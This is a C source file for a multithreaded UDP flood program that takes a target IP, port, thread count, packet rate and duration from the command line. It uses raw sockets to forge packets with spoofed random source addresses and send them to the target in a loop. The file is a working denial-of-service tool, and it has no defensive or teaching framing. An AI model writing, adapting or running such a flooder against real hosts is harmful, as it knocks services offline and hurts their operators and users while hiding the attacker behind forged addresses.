#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <pthread.h>
#include <time.h>
#include <errno.h>

#define PACKET_SIZE 60  // total packet size approx, can adjust
#define MAX_THREADS 256

struct flood_params {
    char target_ip[INET_ADDRSTRLEN];
    int target_port;
    int threads;
    int pps;      // packets per second, -1 no limit
    int duration; // flood duration in seconds
};

unsigned short checksum(void *b, int len) {
    unsigned short *buf = b;
    unsigned int sum = 0;
    unsigned short result;

    for (sum = 0; len > 1; len -= 2)
        sum += *buf++;
    if (len == 1)
        sum += *(unsigned char*)buf;
    sum = (sum >> 16) + (sum & 0xffff);
    sum += (sum >> 16);
    result = ~sum;
    return result;
}

void setup_ip_header(struct iphdr *ip, const char *src_ip, const char *dst_ip) {
    ip->ihl = 5;
    ip->version = 4;
    ip->tos = 0;
    ip->tot_len = htons(PACKET_SIZE);
    ip->id = htons(rand() % 65535);
    ip->frag_off = 0;
    ip->ttl = 64;
    ip->protocol = IPPROTO_UDP;
    ip->check = 0;
    ip->saddr = inet_addr(src_ip);  // spoofed source IP
    ip->daddr = inet_addr(dst_ip);
    ip->check = checksum((unsigned short*)ip, sizeof(struct iphdr));
}

struct pseudo_header {
    u_int32_t src_addr;
    u_int32_t dst_addr;
    u_int8_t zero;
    u_int8_t protocol;
    u_int16_t udp_length;
};

unsigned short udp_checksum(const struct iphdr *ip, const struct udphdr *udp, const char *payload, int payload_len) {
    char buf[PACKET_SIZE];
    struct pseudo_header psh;
    int psize = sizeof(struct pseudo_header) + sizeof(struct udphdr) + payload_len;
    char *pseudogram = malloc(psize);

    psh.src_addr = ip->saddr;
    psh.dst_addr = ip->daddr;
    psh.zero = 0;
    psh.protocol = IPPROTO_UDP;
    psh.udp_length = htons(sizeof(struct udphdr) + payload_len);

    memcpy(pseudogram, &psh, sizeof(struct pseudo_header));
    memcpy(pseudogram + sizeof(struct pseudo_header), udp, sizeof(struct udphdr));
    memcpy(pseudogram + sizeof(struct pseudo_header) + sizeof(struct udphdr), payload, payload_len);

    unsigned short checksum_result = checksum((unsigned short*)pseudogram, psize);

    free(pseudogram);
    return checksum_result;
}

void setup_udp_header(struct udphdr *udp, int src_port, int dst_port, const struct iphdr *ip) {
    udp->source = htons(src_port);
    udp->dest = htons(dst_port);
    udp->len = htons(sizeof(struct udphdr));
    udp->check = 0; // checksum optional for UDP

    // For authenticity, checksum can be calculated as done in udp_checksum function with optional payload
}

void *flood_thread(void *arg) {
    struct flood_params *params = (struct flood_params *)arg;
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sock < 0) {
        perror("Could not open raw socket.");
        pthread_exit(NULL);
    }

    int one = 1;
    if (setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one)) < 0) {
        perror("setsockopt() - Cannot set HDRINCL");
        close(sock);
        pthread_exit(NULL);
    }

    char packet[PACKET_SIZE];
    struct iphdr *ip = (struct iphdr *)packet;
    struct udphdr *udp = (struct udphdr *)(packet + sizeof(struct iphdr));
    struct sockaddr_in sin;

    sin.sin_family = AF_INET;
    sin.sin_port = htons(params->target_port);
    sin.sin_addr.s_addr = inet_addr(params->target_ip);

    time_t end_time = time(NULL) + params->duration;

    while (time(NULL) < end_time) {
        memset(packet, 0, PACKET_SIZE);

        // Spoof source IP - random local private IP range (example 10.x.x.x)
        char src_ip[INET_ADDRSTRLEN];
        snprintf(src_ip, sizeof(src_ip), "10.%u.%u.%u", rand() % 255, rand() % 255, rand() % 255);

        setup_ip_header(ip, src_ip, params->target_ip);
        setup_udp_header(udp, rand() % 65535, params->target_port, ip);

        // Send packet
        if (sendto(sock, packet, PACKET_SIZE, 0, (struct sockaddr *)&sin, sizeof(sin)) < 0) {
            perror("sendto failed");
        }

        if (params->pps > 0) {
            usleep(1000000 / params->pps);
        }
    }
    close(sock);
    pthread_exit(NULL);
}

int main(int argc, char *argv[]) {
    if (argc != 6) {
        printf("Usage: %s <target_ip> <port> <threads> <pps (-1=no limit)> <time>\n", argv[0]);
        return -1;
    }

    struct flood_params params;
    strncpy(params.target_ip, argv[1], INET_ADDRSTRLEN-1);
    params.target_port = atoi(argv[2]);
    params.threads = atoi(argv[3]);
    params.pps = atoi(argv[4]);
    params.duration = atoi(argv[5]);

    if (params.threads < 1 || params.threads > MAX_THREADS) {
        fprintf(stderr, "Invalid thread count. Max = %d\n", MAX_THREADS);
        return -1;
    }
    if (params.duration < 1) {
        fprintf(stderr, "Time must be positive\n");
        return -1;
    }

    srand(time(NULL));

    printf("All parameters accepted, initiating flood.\n");
    printf("Flood started...\n");

    pthread_t thread_ids[MAX_THREADS];
    for (int i = 0; i < params.threads; i++) {
        if (pthread_create(&thread_ids[i], NULL, flood_thread, &params) != 0) {
            perror("pthread_create failed");
            return -1;
        }
    }

    for (int i = 0; i < params.threads; i++) {
        pthread_join(thread_ids[i], NULL);
    }

    printf("Flood finished.\n");
    return 0;
}
